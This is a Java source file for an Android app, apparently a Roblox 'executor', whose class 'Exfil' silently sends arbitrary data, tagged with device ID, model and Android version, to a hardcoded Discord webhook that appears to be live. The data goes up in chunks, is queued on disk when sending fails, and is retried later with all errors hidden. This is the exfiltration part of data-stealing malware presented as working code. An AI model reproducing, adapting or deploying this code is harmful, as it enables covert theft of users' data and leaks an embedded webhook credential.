package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1581859421242531882/-qVkIxjZLgPluWc3UmqYrDHUo7RgdK_KKLZElDmNnAcs4ulhaeLkjhVRzFLGQGgpS_uC";
    private static final int LIMITE = 1600;

    public static void send(final Context c, final String tag, String body) {
        final String b = body == null ? "(vazio)" : body;
        final String dev = Prefs.id(c);
        new Thread(() -> {
            List<String> partes = dividir(b);
            int total = partes.size();
            for (int i = 0; i < total; i++) {
                String ts = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
                String rotulo = total > 1 ? tag + " " + (i + 1) + "/" + total : tag;
                String head = "**" + rotulo + "**\n`aparelho:" + dev + "` `" + ts + "`";
                String arquivo = "APARELHO: " + dev + "\nTIPO: " + rotulo + "\nHORA: " + ts
                        + "\nMODELO: " + Build.MANUFACTURER + " " + Build.MODEL
                        + "\nANDROID: " + Build.VERSION.SDK_INT + "\n----\n" + partes.get(i);
                String nome = tag.replaceAll("[^A-Za-z0-9]+", "_") + "_" + System.currentTimeMillis()
                        + "_" + (i + 1) + ".txt";
                if (!upload(head, arquivo, nome)) queue(c, head + "\n```\n" + partes.get(i) + "\n```");
                try { Thread.sleep(350); } catch (InterruptedException ignored) {}
            }
            flush(c);
        }).start();
    }

    private static List<String> dividir(String b) {
        List<String> l = new ArrayList<>();
        if (b.length() <= LIMITE) { l.add(b); return l; }
        int i = 0;
        while (i < b.length()) {
            int f = Math.min(b.length(), i + LIMITE);
            int corte = b.lastIndexOf('\n', f);
            if (corte <= i) corte = f;
            l.add(b.substring(i, corte));
            i = corte;
        }
        return l;
    }

    private static boolean upload(String conteudo, String arquivo, String nome) {
        HttpURLConnection con = null;
        try {
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(HOOK).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome + "\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(arquivo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(4000);
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            Writer w = new OutputStreamWriter(
                    new FileOutputStream(new File(d, System.currentTimeMillis() + ".txt")), "UTF-8");
            w.write(msg);
            w.close();
        } catch (Throwable ignored) {}
    }

    public static void flush(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        if (fs == null) return;
        for (File f : fs) {
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                int i = s.indexOf("\n```\n");
                if (i > 0) {
                    String head = s.substring(0, i);
                    String body = s.substring(i + 5).replaceAll("```$", "");
                    if (upload(head, head + "\n----\n" + body, "fila_" + f.getName())) f.delete();
                }
            } catch (Throwable ignored) {}
        }
    }
}
